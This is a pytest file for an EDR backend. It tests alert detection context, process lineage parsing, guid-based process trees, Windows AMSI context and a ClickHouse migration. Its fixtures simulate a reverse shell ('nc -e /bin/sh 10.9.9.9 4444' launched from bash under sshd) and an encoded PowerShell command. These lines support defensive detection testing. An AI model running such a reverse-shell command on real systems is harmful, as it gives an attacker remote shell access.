"""Detection context (agent contract docs/contratos/deteccao-contexto.md, ClickHouse 0008): the alert detail's
`context` block (process, parent, lineage, user, target), its fallback for older agents, the defensive lineage
parser, and the process tree by `process_guid` (exact, immune to pid reuse) with the alert's own lineage."""

import itertools
import json
import shutil
import time
from datetime import UTC, datetime

import pytest

from openedr import alerts, clickhouse, search
from openedr.http import ApiError
from openedr.settings import get_settings
from tests import agent_rows as ar
from tests.conftest import auth, enroll, feed_request, login, make_enrollment_token, make_tenant, make_user

BOOT = "1a2b3c4d"
G_SSHD, G_BASH, G_NC, G_CHILD = (f"{BOOT}:{p}:{t}" for p, t in ((100, 50), (200, 900), (300, 950), (400, 990)))


@pytest.fixture
def org(api, gw):
    tenant = make_tenant()
    _, analyst = make_user(tenant, "analyst")
    device = enroll(gw, make_enrollment_token(tenant))
    return {"tenant": tenant, "device": device, "analyst": login(api, analyst)}


def _post(gw, device, items, batch_id=1):
    body, headers = feed_request(device, items, batch_id=batch_id)
    r = gw.post(f"/devices/{device['device_id']}/feeds/x", content=body, headers=headers)
    assert r.status_code == 202, r.text


LINEAGE = [
    {"guid": G_NC, "pid": 300, "ppid": 200, "exe": "/usr/bin/nc", "cmdline": "nc -e /bin/sh 10.9.9.9 4444",
     "uid": 1000, "user": "ana", "euid": 0, "start": 1793561700},
    {"guid": G_BASH, "pid": 200, "ppid": 100, "exe": "/usr/bin/bash", "cmdline": "bash -i", "uid": 1000,
     "user": "ana", "euid": 1000},
    {"guid": G_SSHD, "pid": 100, "ppid": 1, "exe": "/usr/sbin/sshd", "cmdline": "sshd: ana [priv]", "uid": 0,
     "user": "root", "euid": 0},
]  # fmt: skip


def _with_context(alert_id, ts, **extra):
    row = ar.detection(alert_id, 300, exe="/usr/bin/nc", user="ana", ts=ts)
    row["columns"].update(
        uid="1000",
        ppid="200",
        parent_exe="/usr/bin/bash",
        process_guid=G_NC,
        parent_guid=G_BASH,
        process_start="1793561700",
        parent_cmdline="bash -i",
        euid="0",
        euser="root",
        gid="1000",
        loginuid="1000",
        login_user="ana",
        session_id="7",
        tty="pts/3",
        lineage=json.dumps(LINEAGE),
        target_kind="network",
        target_address="10.9.9.9",
        target_port="4444",
        context_source="engine",
        **extra,
    )
    return row


def _alert(api, token, external_id):
    r = api.get("/api/alerts", params={"status": ""}, headers=auth(token))
    assert r.status_code == 200, r.text
    listed = {a["external_id"]: a for a in r.json()["items"]}[external_id]
    detail = api.get(f"/api/alerts/{listed['id']}", headers=auth(token))
    assert detail.status_code == 200, detail.text
    return listed, detail.json()


def test_the_alert_detail_carries_the_agents_context(api, gw, org):
    now = int(time.time())
    _post(gw, org["device"], [_with_context("c-1", now - 5)])
    listed, a = _alert(api, org["analyst"], "c-1")
    # the list stays light: the flat columns, never the parsed block
    assert "context" not in listed["summary"] and listed["summary"]["process_guid"] == G_NC
    assert listed["summary"]["login_user"] == "ana" and listed["summary"]["tty"] == "pts/3"
    ctx = a["context"]
    assert ctx["source"] == "engine"
    assert ctx["process"] == {
        "guid": G_NC,
        "pid": 300,
        "ppid": 200,
        "exe": "/usr/bin/nc",
        "cmdline": "/usr/bin/nc -e /bin/sh 10.9.9.9 4444",
        "start": 1793561700,
        "sha256": "",
    }
    assert ctx["parent"] == {"guid": G_BASH, "pid": 200, "exe": "/usr/bin/bash", "cmdline": "bash -i", "user": "ana"}
    assert [n["exe"] for n in ctx["lineage"]] == ["/usr/bin/nc", "/usr/bin/bash", "/usr/sbin/sshd"]
    assert ctx["lineage"][2] == LINEAGE[2]
    assert ctx["user"] == {
        "uid": "1000",
        "user": "ana",
        "euid": "0",
        "euser": "root",
        "gid": "1000",
        "loginuid": "1000",
        "login_user": "ana",
        "session_id": "7",
        "tty": "pts/3",
        # Windows-only fields (contract §8): empty for a Linux agent
        "user_sid": "",
        "integrity": "",
        "elevated": "",
        "elevation_type": "",
    }
    assert ctx["target"] == {"kind": "network", "path": "", "address": "10.9.9.9", "port": "4444"}
    assert ctx["container"] is None
    row = (
        clickhouse.client()
        .query(
            "SELECT process_guid, parent_guid, login_user, tty, target_kind, context_source, "
            "JSONLength(lineage) FROM ev_detection FINAL WHERE alert_id = 'c-1'"
        )
        .result_rows
    )
    assert row == [(G_NC, G_BASH, "ana", "pts/3", "network", "engine", 3)]


def test_an_older_agent_still_gets_a_context_from_the_legacy_columns(api, gw, org):
    _post(gw, org["device"], [ar.detection("c-old", 42, exe="/usr/bin/nc")])
    listed, a = _alert(api, org["analyst"], "c-old")
    ctx = a["context"]
    assert ctx["source"] == "legacy" and ctx["lineage"] == [] and ctx["target"] is None
    assert (ctx["process"]["pid"], ctx["process"]["exe"], ctx["process"]["guid"]) == (42, "/usr/bin/nc", "")
    assert (ctx["parent"]["pid"], ctx["parent"]["exe"]) == (1, "bash")
    assert ctx["user"]["user"] == "root" and ctx["user"]["login_user"] == ""
    assert listed["summary"]["process_guid"] == "" and listed["summary"]["context_source"] == ""


@pytest.mark.parametrize(
    "raw",
    ["{not json", '{"pid": 1}', "[1, 2, null]", json.dumps("text"), "", json.dumps([[]] * 3)],
)
def test_an_invalid_lineage_is_ignored_never_an_error(raw):
    assert alerts.lineage(raw) == []
    ctx = alerts.context({"pid": "7", "exe": "/bin/x", "lineage": raw, "process_guid": "not-a-guid"})
    assert ctx["lineage"] == [] and ctx["process"]["guid"] == "" and ctx["process"]["pid"] == 7


def test_the_lineage_is_typed_and_bounded():
    huge = [{"pid": i, "exe": "/x" * 260, "cmdline": "y" * 1030, "guid": f"{BOOT}:{i}:1"} for i in range(1, 36)]
    nodes = alerts.lineage(json.dumps([{"pid": "12", "uid": -1, "start": True, "user": 5, "guid": "BAD"}, *huge]))
    assert nodes[0] == {"pid": 12}  # text numbers parse; negative, boolean and non-text values are dropped
    assert len(nodes) == alerts.LINEAGE_NODES
    assert len(nodes[1]["exe"]) == alerts.LINEAGE_PATH_LIMIT and len(nodes[1]["cmdline"]) == 1030  # whole
    # a column past the gateway's value ceiling cannot be valid JSON once clipped: ignored, never an error
    assert alerts.lineage(json.dumps([{"pid": 1, "cmdline": "z" * alerts.LINEAGE_RAW_LIMIT}])) == []


def test_a_long_command_line_is_kept_whole_up_to_the_column_bound():
    """Agent contract §24 (30/11/2026): a long bash or PowerShell command line is the evidence; the summary, the
    context and the lineage keep it whole up to the gateway's column bound instead of its first KiB."""
    script = "bash -c '" + "echo step; " * 3000 + "'"  # ~33 KB
    parent = "powershell.exe -NoProfile -EncodedCommand " + "QQBC" * 5000  # ~20 KB
    raw = json.dumps([{"pid": 2, "cmdline": script, "guid": f"{BOOT}:2:1"}, {"pid": 1, "cmdline": parent}])
    ctx = alerts.context({"pid": "2", "exe": "/bin/bash", "cmdline": script, "parent_cmdline": parent, "lineage": raw})
    assert ctx["process"]["cmdline"] == script and ctx["parent"]["cmdline"] == parent
    assert ctx["lineage"][0]["cmdline"] == script and ctx["lineage"][1]["cmdline"] == parent
    assert alerts._clip_key("cmdline", script) == script and alerts._clip_key("parent_cmdline", parent) == parent
    assert len(alerts._clip_key("details", script)) == alerts.SUMMARY_LIMIT, "other text keeps the summary limit"
    assert len(alerts._clip_key("cmdline", "x" * (alerts.CMDLINE_LIMIT + 5))) == alerts.CMDLINE_LIMIT


def test_an_av_detection_names_the_file_from_target_path_and_the_opener_in_exe(api, gw, org):
    now = int(time.time())
    sha = "ab" * 32
    new = ar.detection("av-new", 77, "informational", name="AV Alert Forwarding", exe="/usr/bin/cp", ts=now - 3)
    new["columns"].update(
        details=f"detectionName=Linux/Test avSeverity=4 bloqueado=false detectOnly=true sha256={sha} id=oa-1",
        target_kind="file",
        target_path="/usr/lib/evil.so",
        subject="/usr/lib/evil.so",
    )
    old = ar.detection("av-old", 78, "informational", name="AV Alert Forwarding", exe="/tmp/evil", ts=now - 2)
    old["columns"]["details"] = f"detectionName=Linux/Test avSeverity=4 bloqueado=false detectOnly=true sha256={sha}"
    _post(gw, org["device"], [new, old])
    _, a_new = _alert(api, org["analyst"], "av-new")
    _, a_old = _alert(api, org["analyst"], "av-old")
    assert a_new["summary"]["path"] == "/usr/lib/evil.so" and a_new["summary"]["exe"] == "/usr/bin/cp"
    assert a_new["summary"]["detect_only_reason"] == "system_path"
    assert a_new["context"]["target"]["path"] == "/usr/lib/evil.so"
    assert a_new["context"]["process"]["exe"] == "/usr/bin/cp" and a_new["context"]["process"]["sha256"] == sha
    assert a_old["summary"]["path"] == "/tmp/evil" and a_old["summary"]["detect_only_reason"] == "circuit_open"


def test_the_process_tree_by_guid_is_exact_and_uses_the_alerts_lineage(api, gw, org):
    now = int(time.time())
    dev = org["device"]["device_id"]
    _post(
        gw,
        org["device"],
        [
            # sshd started long ago: no exec in the window, only the alert's lineage knows it
            ar.process(200, 100, "/usr/bin/bash", "bash -i", now - 60, guid=G_BASH, parent_guid=G_SSHD),
            ar.process(300, 200, "/usr/bin/nc", "nc -e /bin/sh", now - 50, guid=G_NC, parent_guid=G_BASH),
            ar.process(400, 300, "/bin/sh", "sh", now - 40, guid=G_CHILD, parent_guid=G_NC),
            # pid 300 reused by an unrelated process after nc: the pid tree would pick it, the guid tree never
            ar.process(300, 1, "/usr/bin/cron", "cron", now - 30, guid=f"{BOOT}:300:5000", parent_guid=f"{BOOT}:1:1"),
            _with_context("c-tree", now - 45),
        ],
    )
    t = org["analyst"]
    listed, _ = _alert(api, t, "c-tree")
    r = api.get(
        f"/api/devices/{dev}/process-tree",
        params={"guid": G_NC, "alert_id": listed["id"]},
        headers=auth(t),
    )
    assert r.status_code == 200, r.text
    tree = r.json()
    assert tree["key"] == "guid"
    assert tree["process"]["columns"]["path"] == "/usr/bin/nc"
    assert tree["process"]["columns"]["process_guid"] == G_NC
    assert [a["columns"]["path"] for a in tree["ancestors"]] == ["/usr/bin/bash"]
    assert [c["columns"]["path"] for c in tree["children"]] == ["/bin/sh"]
    assert [n["exe"] for n in tree["lineage"]] == ["/usr/bin/nc", "/usr/bin/bash", "/usr/sbin/sshd"]
    by_pid = api.get(f"/api/devices/{dev}/process-tree", params={"pid": 300}, headers=auth(t)).json()
    assert by_pid["key"] == "pid" and by_pid["process"]["columns"]["path"] == "/usr/bin/cron"
    assert by_pid["lineage"] == []


def test_the_process_tree_refuses_bad_keys_and_other_tenants(api, gw, org):
    dev = org["device"]["device_id"]
    t = org["analyst"]
    assert api.get(f"/api/devices/{dev}/process-tree", headers=auth(t)).status_code == 400
    assert api.get(f"/api/devices/{dev}/process-tree", params={"guid": "1:x"}, headers=auth(t)).status_code == 400
    # '$' of a match() accepts a final newline: the guid is checked whole (fullmatch), like alerts.GUID_RE
    newline = api.get(f"/api/devices/{dev}/process-tree", params={"guid": f"{G_NC}\n"}, headers=auth(t))
    assert newline.status_code == 400
    _post(gw, org["device"], [_with_context("c-own", int(time.time()) - 5)])
    listed, _ = _alert(api, t, "c-own")
    other = login(api, make_user(make_tenant(), "analyst")[1])
    params = {"guid": G_NC, "alert_id": listed["id"]}
    assert api.get(f"/api/devices/{dev}/process-tree", params=params, headers=auth(other)).status_code == 404
    # an alert of another device of the same tenant is not this device's lineage
    second = enroll(gw, make_enrollment_token(org["tenant"]))
    r = api.get(f"/api/devices/{second['device_id']}/process-tree", params=params, headers=auth(t))
    assert r.status_code == 404


def test_the_search_registry_knows_the_context_fields(api, org):
    schema = api.get("/api/search/schema", headers=auth(org["analyst"])).json()["feeds"]
    det = {f["name"] for f in schema["detections"]["fields"]}
    proc = {f["name"] for f in schema["process_events"]["fields"]}
    assert set(alerts.CONTEXT_KEYS) | {"lineage"} <= det
    assert {"process_guid", "parent_guid", "euid"} <= proc


# --- Windows agent (contract §2 `win:<pid>:<CreateTime>`, §8 user_sid/integrity/elevated) ---------------------

W_PS, W_EXPLORER = "win:4242:133000000000000000", "win:900:132999999999999999"
PS_EXE = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"


def _av_row(columns):
    return alerts.FeedRow("av_events", columns, "e-win-1", datetime.now(UTC))


def test_a_windows_amsi_detection_carries_the_callers_context():
    lineage = [
        {"guid": W_PS, "pid": 4242, "ppid": 900, "exe": PS_EXE, "user": r"CORP\ana",
         "user_sid": "S-1-5-21-1-2-3-1001", "integrity": "high", "start": 1793561700},
        {"guid": W_EXPLORER, "pid": 900, "exe": r"C:\Windows\explorer.exe", "user": r"CORP\ana"},
    ]  # fmt: skip
    c = {
        "kind": "clean", "trigger": "amsi", "scan_type": "amsi", "result": "blocked", "succeeded": "true",
        "threat_name": "Troj/PS-A", "path": r"C:\Users\ana\x.ps1", "pid": "4242", "process_path": PS_EXE,
        "process_guid": W_PS, "parent_guid": W_EXPLORER, "ppid": "900", "parent_exe": r"C:\Windows\explorer.exe",
        "user": r"CORP\ana", "user_sid": "S-1-5-21-1-2-3-1001", "integrity": "high", "elevated": "true",
        "session_id": "2", "lineage": json.dumps(lineage), "target_kind": "file",
        "target_path": r"C:\Users\ana\x.ps1", "context_source": "proc",
    }  # fmt: skip
    a = alerts._from_av(c, _av_row(c))
    ctx = a["summary"]["context"]
    assert (ctx["source"], ctx["process"]["guid"], ctx["process"]["exe"]) == ("proc", W_PS, PS_EXE)
    assert (ctx["parent"]["guid"], ctx["parent"]["exe"]) == (W_EXPLORER, r"C:\Windows\explorer.exe")
    user = ctx["user"]
    assert (user["user"], user["user_sid"], user["integrity"], user["elevated"]) == (
        r"CORP\ana",
        "S-1-5-21-1-2-3-1001",
        "high",
        "true",
    )
    assert ctx["lineage"][0]["integrity"] == "high" and ctx["lineage"][0]["user_sid"] == "S-1-5-21-1-2-3-1001"
    assert ctx["target"]["kind"] == "file" and ctx["target"]["path"] == r"C:\Users\ana\x.ps1"


def test_an_av_row_gets_a_context_only_when_the_agent_sent_one():
    c = {"kind": "clean", "trigger": "scan", "threat_name": "EICAR", "path": r"C:\x", "succeeded": "false"}
    assert "context" not in alerts._from_av(c, _av_row(c))["summary"]
    scan = {**c, "target_kind": "file", "target_path": r"C:\x"}
    ctx = alerts._from_av(scan, _av_row(scan))["summary"]["context"]
    # a scheduled scan has no actor: only the target, nothing invented about a process
    assert (ctx["target"]["path"], ctx["lineage"], ctx["process"]["guid"]) == (r"C:\x", [], "")


def test_windows_guids_are_accepted_and_malformed_ones_refused():
    assert alerts._guid(W_PS) == W_PS and search.GUID_RE.fullmatch(W_PS)
    for bad in ("win:x:1", "win:1:", "WIN:1:2", "win:1:2:3", "winx:1:2"):
        assert alerts._guid(bad) == "" and not search.GUID_RE.fullmatch(bad), bad
    assert not search.GUID_RE.fullmatch(f"{W_PS}\n")  # the tree's key is checked whole (alerts._guid strips first)


def test_the_windows_tree_by_guid_names_the_start_not_the_exit(api, gw, org):
    now = int(time.time())
    dev = org["device"]["device_id"]

    def win(pid, parent, path, ts, guid, parent_guid, action):
        row = ar.process(pid, parent, path, "", ts, guid=guid, parent_guid=parent_guid)
        row["columns"].update(action=action, source="etw", win_subject="Process")
        row["columns"].pop("mode", None)
        return row

    _post(
        gw,
        org["device"],
        [
            win(4242, 900, PS_EXE, now - 60, W_PS, W_EXPLORER, "start"),
            # the exit carries the same guid and is newer: the tree must still name the start
            win(4242, 900, PS_EXE, now - 10, W_PS, W_EXPLORER, "exit"),
            win(5000, 4242, r"C:\Windows\System32\whoami.exe", now - 30, "win:5000:133000000000000999", W_PS, "start"),
        ],
    )
    r = api.get(f"/api/devices/{dev}/process-tree", params={"guid": W_PS}, headers=auth(org["analyst"]))
    assert r.status_code == 200, r.text
    tree = r.json()
    assert tree["process"]["columns"]["action"] == "start"
    assert [c["columns"]["path"] for c in tree["children"]] == [r"C:\Windows\System32\whoami.exe"]


def test_a_guid_with_a_final_newline_is_refused_and_never_followed():
    with pytest.raises(ApiError) as bad:
        search.process_tree_by_guid("t", "d", f"{G_NC}\n", datetime.now(UTC))
    assert bad.value.status == 400
    assert search.GUID_RE.fullmatch(f"{G_BASH}\n") is None and search.GUID_RE.fullmatch(G_BASH)


def test_the_guid_tree_narrows_each_hop_by_the_process_start_without_changing_the_tree(gw, org, monkeypatch):
    now = int(time.time())
    dev = org["device"]["device_id"]
    _post(
        gw,
        org["device"],
        [
            ar.process(200, 100, "/usr/bin/bash", "bash -i", now - 60, guid=G_BASH, parent_guid=G_SSHD),
            ar.process(300, 200, "/usr/bin/nc", "nc -e /bin/sh", now - 50, guid=G_NC, parent_guid=G_BASH),
            ar.process(400, 300, "/bin/sh", "sh", now - 40, guid=G_CHILD, parent_guid=G_NC),
        ],
    )
    calls: list[tuple[str, dict]] = []
    real = clickhouse.tenant_query

    def spy(tenant_id, sql, parameters=None):
        calls.append((sql, dict(parameters or {})))
        return real(tenant_id, sql, parameters)

    monkeypatch.setattr(clickhouse, "tenant_query", spy)
    tenant, at = str(org["tenant"]), datetime.now(UTC)

    def ids(tree):
        rows = [tree["process"], *tree["ancestors"], *tree["children"]]
        return [r["event_id"] if r else None for r in rows]

    full = search.process_tree_by_guid(tenant, dev, G_NC, at)
    full_calls, calls[:] = list(calls), []
    starts = {G_NC: now - 55, G_BASH: now - 65, G_SSHD: now - 3600}
    narrow = search.process_tree_by_guid(tenant, dev, G_NC, at, starts)
    assert ids(narrow) == ids(full) and len(ids(full)) == 3 and full["process"]["columns"]["path"] == "/usr/bin/nc"
    # every scan lets the bloom filters on process_guid / parent_guid work under FINAL
    assert all(sql.rstrip().endswith("SETTINGS use_skip_indexes_if_final = 1") for sql, _ in full_calls + calls)

    def floors(cs):
        return [min(v for v in params.values() if isinstance(v, datetime)) for sql, params in cs]

    # nc, bash and sshd (absent: no exec in the window) + children; with the starts, nc and bash are found in the
    # first, short scan (one day before the start); sshd's miss pays the full window, as before, and then one scan
    # after bash's exec (an inventory row taken later would name it)
    assert len(full_calls) == 5 and len(calls) == 6
    day = 86400
    assert [round((at - f).total_seconds() / day) for f in floors(full_calls)[:4]] == [31, 31, 31, 0]
    assert [round((at - f).total_seconds() / day) for f in floors(calls)[:5]] == [1, 1, 1, 31, 0]


def test_a_windows_exit_alone_in_the_short_scan_falls_back_to_the_whole_window(gw, org):
    """The short scan only answers when it is sure: an exec there, or 10 rows (the same top 10 as the whole window).
    An exit alone there (its start is older, clock skew) must still name the start, like without the start time."""
    now = int(time.time())
    dev, guid = org["device"]["device_id"], "win:4242:133000000000000000"

    def win(ts, action):
        row = ar.process(4242, 900, r"C:\x.exe", "", ts, guid=guid, parent_guid="win:900:1")
        row["columns"].update(action=action)
        return row

    _post(gw, org["device"], [win(now - 3 * 86400, "start"), win(now - 10, "exit")])
    tenant, at = str(org["tenant"]), datetime.now(UTC)
    plain = search.process_tree_by_guid(tenant, dev, guid, at)
    narrow = search.process_tree_by_guid(tenant, dev, guid, at, {guid: now - 60})
    assert plain["process"]["columns"]["action"] == narrow["process"]["columns"]["action"] == "start"
    assert plain["process"]["event_id"] == narrow["process"]["event_id"]


def test_migration_0008_changes_the_views_in_place_and_loses_no_row(tmp_path, monkeypatch):
    """0008 alters mv_ev_detection / mv_ev_process with MODIFY QUERY: a DROP + CREATE would lose every row `events`
    received between the two statements (migrate() backfills only views that did not exist). An event is inserted
    after every statement of the migration: all of them reach the typed tables. Re-running 0008 is a no-op, and the
    rows from before it keep '' in the new columns."""
    db = f"{get_settings().clickhouse_database}_m8"
    source = clickhouse.MIGRATIONS_DIR
    for path in sorted(source.glob("*.sql")):
        if path.stem < "0008":
            shutil.copy(path, tmp_path / path.name)
    admin = clickhouse._new_client(None)
    real = clickhouse._new_client
    seq = itertools.count(1)
    sent: list[int] = []

    def put() -> None:
        n = next(seq)
        sent.append(n)
        now = datetime.now(UTC)
        cols = {"process_guid": f"{BOOT}:{n}:1", "parent_guid": f"{BOOT}:1:1", "pid": str(n)}
        det = {**cols, "alert_id": f"m8-{n}", "name": "x", "severity": "high", "login_user": "ana"}
        proc = {**cols, "euid": "0", "action": "Start"}
        admin.insert(
            "events",
            [
                ["t-m8", "d-m8", "detections", f"d{n:063d}", now, 0, "", now, n, 0, det],
                ["t-m8", "d-m8", "process_events", f"p{n:063d}", now, 0, "", now, n, 1, proc],
            ],
            database=db,
            column_names=clickhouse.EVENT_COLUMNS,
        )

    def spying_client(database):
        c = real(database)
        command = c.command

        def command_then_insert(sql, *args, **kwargs):
            out = command(sql, *args, **kwargs)
            put()  # an agent batch arriving right after this statement
            return out

        c.command = command_then_insert
        return c

    monkeypatch.setenv("OPENEDR_CLICKHOUSE_DATABASE", db)
    get_settings.cache_clear()
    monkeypatch.setattr(clickhouse, "MIGRATIONS_DIR", tmp_path)
    try:
        admin.command(f"DROP DATABASE IF EXISTS {db}")
        clickhouse.migrate()
        put()  # before 0008: written by the old views
        shutil.copy(source / "0008_detection_context.sql", tmp_path)
        monkeypatch.setattr(clickhouse, "_new_client", spying_client)
        assert clickhouse.migrate() == ["0008_detection_context"]
        before_rerun = len(sent)
        assert before_rerun > 20  # one insert per statement of 0008 (and the ledger's own)
        admin.command(
            f"ALTER TABLE {db}.schema_migrations DELETE WHERE version = '0008_detection_context'",
            settings={"mutations_sync": 2},
        )
        assert clickhouse.migrate() == ["0008_detection_context"]  # re-run: every statement is idempotent
        put()
        views = admin.query(
            "SELECT name FROM system.tables WHERE database = {db:String} AND engine = 'MaterializedView' "
            "AND name IN ('mv_ev_detection', 'mv_ev_process')",
            parameters={"db": db},
        ).result_rows
        assert sorted(v for (v,) in views) == ["mv_ev_detection", "mv_ev_process"]
        lake = real(db)
        det = dict(lake.query("SELECT toUInt32(pid), process_guid FROM ev_detection FINAL").result_rows)
        proc = dict(lake.query("SELECT pid, process_guid FROM ev_process FINAL").result_rows)
        assert sorted(det) == sorted(proc) == sent  # no event lost, whatever statement it followed
        assert det[1] == proc[1] == ""  # from before 0008: the new columns stay empty
        assert det[sent[-1]] == proc[sent[-1]] == f"{BOOT}:{sent[-1]}:1"
        n = {"n": sent[-1]}
        last = lake.query("SELECT login_user FROM ev_detection FINAL WHERE pid = {n:UInt32}", parameters=n)
        euid = lake.query("SELECT euid, action FROM ev_process FINAL WHERE pid = {n:UInt32}", parameters=n)
        lake.close()
        assert last.result_rows == [("ana",)] and euid.result_rows == [(0, "start")]
    finally:
        monkeypatch.undo()
        get_settings.cache_clear()
        clickhouse.reset_client()
        admin.command(f"DROP DATABASE IF EXISTS {db}")
        admin.close()
